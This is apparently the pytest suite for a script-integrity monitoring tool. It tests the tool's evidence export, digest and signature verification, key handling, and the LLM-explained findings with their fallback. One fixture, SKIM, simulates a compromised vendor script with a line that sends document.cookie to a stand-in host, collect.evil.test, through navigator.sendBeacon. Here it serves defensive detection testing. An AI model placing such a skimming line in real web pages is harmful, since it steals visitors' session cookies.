"""The evidence and explain commands."""

from __future__ import annotations

import json
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
from typer.testing import CliRunner

from script_sentinel import evidence
from script_sentinel.cli import EXIT_EVIDENCE_GAPS, app
from tests.conftest import FixtureSite

runner = CliRunner()

WIDGET = b"(function(){window.q=[];q.push('load');})();"
SKIM = WIDGET.replace(
    b"q.push('load');",
    b"q.push('load');navigator.sendBeacon('https://collect.evil.test/c',document.cookie);",
)
UNREACHABLE_LLM = {
    "SENTINEL_EXPLAINER": "llm",
    "SENTINEL_LLM_BASE_URL": "http://127.0.0.1:9/v1",
    "SENTINEL_LLM_MODEL": "tiny",
    "SENTINEL_LLM_TIMEOUT_SECONDS": "2",
}


def _invoke(*args: str, env: dict[str, str] | None = None) -> tuple[int, str]:
    result = runner.invoke(app, list(args), env=env)
    return result.exit_code, result.output


@pytest.fixture
def shop(sqlite_url: str, fixture_site: FixtureSite, cdn: FixtureSite) -> list[str]:
    """A shop scanned twice, the second time with a compromised vendor: --url args."""
    url = ["--url", sqlite_url]
    vendor = cdn.url("/sdk/widget.js")
    cdn.set("/sdk/widget.js", WIDGET, content_type="text/javascript")
    fixture_site.page("/checkout", f'<script src="{vendor}"></script>')
    _invoke("sites", "add", "shop", "-o", fixture_site.origin, *url)
    _invoke("pages", "add", "shop", fixture_site.url("/checkout"), "--payment", *url)
    assert _invoke("scan", "run", "shop", *url)[0] == 0
    cdn.set("/sdk/widget.js", SKIM, content_type="text/javascript")
    assert _invoke("scan", "run", "shop", *url)[0] == 0
    return url


def _finding_id(url: list[str]) -> str:
    code, out = _invoke("findings", "list", "shop", "--json", *url)
    assert code == 0
    finding_id: str = json.loads(out)[0]["id"]
    return finding_id


def test_export_prints_json_or_markdown_and_gates_on_gaps(shop: list[str]) -> None:
    code, out = _invoke("evidence", "export", "shop", *shop)
    assert code == 0
    doc = json.loads(out)
    assert doc["schema"] == evidence.SCHEMA
    assert evidence.verify_document(doc) == []
    assert doc["period"]["days"] == 90

    code, out = _invoke("evidence", "export", "shop", "--format", "markdown", "--days", "7", *shop)
    assert code == 0
    assert out.startswith("# Script integrity evidence: shop\n")
    assert "(7 days)" in out

    # The vendor script is pending and its critical finding is open.
    code, _ = _invoke("evidence", "export", "shop", "--fail-on-gaps", *shop)
    assert code == EXIT_EVIDENCE_GAPS


def test_export_takes_a_period(shop: list[str]) -> None:
    code, out = _invoke(
        "evidence",
        "export",
        "shop",
        "--since",
        "2026-01-01",
        "--until",
        "2026-02-01T00:00:00+04:00",
        *shop,
    )
    assert code == 0
    doc = json.loads(out)
    assert doc["period"] == {
        "since": "2026-01-01T00:00:00+00:00",
        "until": "2026-01-31T20:00:00+00:00",
        "days": 30.83,
    }
    assert doc["scans"]["total"] == 0
    code, out = _invoke("evidence", "export", "shop", "--since", "last tuesday", *shop)
    assert code == 2
    assert "--since takes an ISO date or time" in out
    # A start after the default end (now). Relative, so the test doesn't expire.
    later = (datetime.now(UTC) + timedelta(days=30)).date().isoformat()
    code, out = _invoke("evidence", "export", "shop", "--since", later, *shop)
    assert code == 2
    assert "the period's start must be before its end" in out
    code, out = _invoke("evidence", "export", "nope", *shop)
    assert code == 1


def test_export_to_a_file_then_verify_and_render(shop: list[str], tmp_path: Path) -> None:
    path = tmp_path / "evidence.json"
    code, out = _invoke("evidence", "export", "shop", "-o", str(path), *shop)
    assert code == 0
    doc = json.loads(path.read_text())
    assert out == (
        f"wrote json evidence for shop ({doc['period']['since'][:10]} to "
        f"{doc['period']['until'][:10]}) to {path}: {doc['result']['pass']} pass, "
        f"{doc['result']['warn']} warn, {doc['result']['fail']} fail; digest "
        f"{doc['digest']['value']}\n"
    )

    code, out = _invoke("evidence", "verify", str(path))
    assert code == 0
    assert out.startswith(f"{path}: digest verified, not signed (shop, ")
    code, out = _invoke("evidence", "verify", str(path), "--against-db", *shop)
    assert code == 0
    assert "and the database still holds its audit head" in out
    code, out = _invoke("evidence", "verify", str(path), "--json")
    assert json.loads(out) == {"file": str(path), "ok": True, "problems": [], "signature": None}

    code, out = _invoke("evidence", "render", str(path))
    assert code == 0
    assert out == evidence.render_markdown(doc)

    markdown = tmp_path / "evidence.md"
    code, out = _invoke(
        "evidence", "export", "shop", "--format", "markdown", "-o", str(markdown), *shop
    )
    assert code == 0
    assert out.startswith("wrote markdown evidence for shop (")
    assert markdown.read_text().startswith("# Script integrity evidence: shop")


def test_verify_and_render_refuse_edited_or_unreadable_files(
    shop: list[str], tmp_path: Path
) -> None:
    path = tmp_path / "evidence.json"
    _invoke("evidence", "export", "shop", "-o", str(path), *shop)
    doc = json.loads(path.read_text())
    doc["checks"][0]["status"] = "fail"
    path.write_text(json.dumps(doc))
    code, out = _invoke("evidence", "verify", str(path))
    assert code == 1
    assert "the digest doesn't match the contents" in out
    code, out = _invoke("evidence", "verify", str(path), "--json")
    assert code == 1
    assert json.loads(out)["ok"] is False
    code, out = _invoke("evidence", "render", str(path))
    assert code == 1
    assert "the digest doesn't match the contents" in out

    code, out = _invoke("evidence", "verify", str(tmp_path / "missing.json"))
    assert code == 2
    assert "can't read" in out
    (tmp_path / "broken.json").write_text("{")
    assert _invoke("evidence", "render", str(tmp_path / "broken.json"))[0] == 2


def test_verify_against_a_database_with_a_rewritten_trail(shop: list[str], tmp_path: Path) -> None:
    path = tmp_path / "evidence.json"
    _invoke("evidence", "export", "shop", "-o", str(path), *shop)
    doc = json.loads(path.read_text())
    doc["audit"]["head_at_end"]["hash"] = "0" * 64
    doc["digest"]["value"] = evidence.canonical_digest(doc)
    path.write_text(json.dumps(doc))
    code, out = _invoke("evidence", "verify", str(path), "--against-db", *shop)
    assert code == 1
    assert "has a different hash now: the trail was rewritten" in out


def test_findings_explain_and_show(shop: list[str]) -> None:
    finding_id = _finding_id(shop)
    code, out = _invoke("findings", "show", finding_id, *shop)
    assert code == 0
    assert "explained by" not in out

    code, out = _invoke("findings", "explain", finding_id, *shop)
    assert code == 0
    lines = out.splitlines()
    assert lines[0] == f"finding {finding_id} (shop): script.changed, open"
    assert lines[3].startswith("  explained by builtin (stored ")
    assert lines[3].endswith("Z); advisory, the severity is the rules'")
    assert lines[5].startswith("  https://") or lines[5].startswith("  http://")
    assert lines[-1].startswith("  Next: ")

    code, out = _invoke("findings", "explain", finding_id, "--json", *shop)
    data = json.loads(out)
    assert data["cached"] is True
    assert data["explainer"] == "builtin"
    assert data["advisory"] is True
    code, out = _invoke("findings", "explain", finding_id, *shop)
    assert ", reused);" in out
    code, out = _invoke("findings", "explain", finding_id, "--refresh", "--json", *shop)
    assert json.loads(out)["cached"] is False

    code, out = _invoke("findings", "show", finding_id, *shop)
    assert out.splitlines()[4].startswith("  explained by builtin (advisory): ")
    code, out = _invoke("findings", "show", finding_id, "--json", *shop)
    [stored] = json.loads(out)["explanations"]
    assert stored["explainer"] == "builtin"

    code, out = _invoke("findings", "explain", "nope", *shop)
    assert code == 2


def test_findings_explain_falls_back_when_the_llm_is_unreachable(shop: list[str]) -> None:
    finding_id = _finding_id(shop)
    result = runner.invoke(app, ["findings", "explain", finding_id, *shop], env=UNREACHABLE_LLM)
    assert result.exit_code == 0
    assert "note: llm:tiny failed (the model endpoint failed: ConnectError); this is the " in (
        result.stderr
    )
    assert "  explained by builtin (not stored); advisory" in result.stdout


def _keygen(tmp_path: Path, name: str, env: dict[str, str] | None = None) -> tuple[Path, str]:
    key = tmp_path / name
    code, out = _invoke("evidence", "keygen", str(key), env=env)
    assert code == 0, out
    key_id = out.strip().rsplit(" ", 1)[-1]
    assert out == f"wrote {key} (private) and {key}.pub (public); key id {key_id}\n"
    return key, key_id


def test_signed_exports_verify_against_the_public_key(shop: list[str], tmp_path: Path) -> None:
    key, key_id = _keygen(tmp_path, "evidence.key")
    other, other_id = _keygen(tmp_path, "other.key")
    path = tmp_path / "evidence.json"
    code, out = _invoke(
        "evidence", "export", "shop", "--signing-key", str(key), "-o", str(path), *shop
    )
    assert code == 0
    assert out.endswith(f"; signed by key {key_id}\n")
    assert json.loads(path.read_text())["signature"]["key_id"] == key_id

    code, out = _invoke(
        "evidence", "verify", str(path), "--public-key", f"{key}.pub", "--against-db", *shop
    )
    assert code == 0, out
    assert out.startswith(
        f"{path}: digest verified, signed by trusted key {key_id} and the database still "
        "holds its audit head (shop, "
    )
    code, out = _invoke("evidence", "verify", str(path))
    assert code == 0
    assert f"signature by key {key_id} intact (give --public-key to check who signed)" in out
    code, out = _invoke("evidence", "verify", str(path), "--public-key", f"{key}.pub", "--json")
    assert json.loads(out)["signature"] == {"key_id": key_id, "trusted": True}

    # Any of several trusted keys will do (key rotation); a different key alone won't.
    code, _ = _invoke(
        "evidence",
        "verify",
        str(path),
        "--public-key",
        f"{other}.pub",
        "--public-key",
        f"{key}.pub",
    )
    assert code == 0
    code, out = _invoke("evidence", "verify", str(path), "--public-key", f"{other}.pub")
    assert code == 1
    assert f"signed by key {key_id}, which is not a trusted key ({other_id})" in out
    code, out = _invoke("evidence", "render", str(path), "--public-key", f"{other}.pub")
    assert code == 1
    code, out = _invoke("evidence", "render", str(path), "--public-key", f"{key}.pub")
    assert code == 0
    assert f"- **Signature:** Ed25519, key `{key_id}`" in out

    # An unsigned export doesn't pass a check that names a trusted key.
    unsigned = tmp_path / "unsigned.json"
    _invoke("evidence", "export", "shop", "-o", str(unsigned), *shop)
    code, out = _invoke("evidence", "verify", str(unsigned), "--public-key", f"{key}.pub")
    assert code == 1
    assert "the document is not signed, and a trusted public key was given" in out


def test_the_signing_key_can_come_from_the_environment(shop: list[str], tmp_path: Path) -> None:
    env = {"SENTINEL_EVIDENCE_SIGNING_KEY_PASSPHRASE": "pw"}
    key, key_id = _keygen(tmp_path, "evidence.key", env=env)
    assert b"ENCRYPTED" in key.read_bytes()
    env["SENTINEL_EVIDENCE_SIGNING_KEY_FILE"] = str(key)
    code, out = _invoke("evidence", "export", "shop", *shop, env=env)
    assert code == 0
    assert json.loads(out)["signature"]["key_id"] == key_id

    code, out = _invoke("evidence", "public-key", env=env)
    assert code == 0
    assert out.startswith("-----BEGIN PUBLIC KEY-----\n")
    assert out.endswith(f"-----END PUBLIC KEY-----\nkey id {key_id}\n")
    assert out.replace(f"key id {key_id}\n", "") == (tmp_path / "evidence.key.pub").read_text()


def test_signing_problems_exit_2(shop: list[str], tmp_path: Path) -> None:
    key, _ = _keygen(tmp_path, "evidence.key")
    code, out = _invoke("evidence", "keygen", str(key))
    assert code == 2
    assert "already exists; not overwriting a key" in out
    code, out = _invoke(
        "evidence", "export", "shop", "--signing-key", str(tmp_path / "nope"), *shop
    )
    assert code == 2
    assert "can't read the signing key" in out
    code, out = _invoke(
        "evidence",
        "export",
        "shop",
        *shop,
        env={"SENTINEL_EVIDENCE_SIGNING_KEY_FILE": str(key) + ".pub"},
    )
    assert code == 2
    assert "not a PEM private key" in out
    code, out = _invoke("evidence", "verify", "x.json", "--public-key", str(key))
    assert code == 2
    assert "is not a PEM public key" in out
    code, out = _invoke("evidence", "public-key")
    assert code == 2
    assert "give a KEYFILE or set SENTINEL_EVIDENCE_SIGNING_KEY_FILE" in out
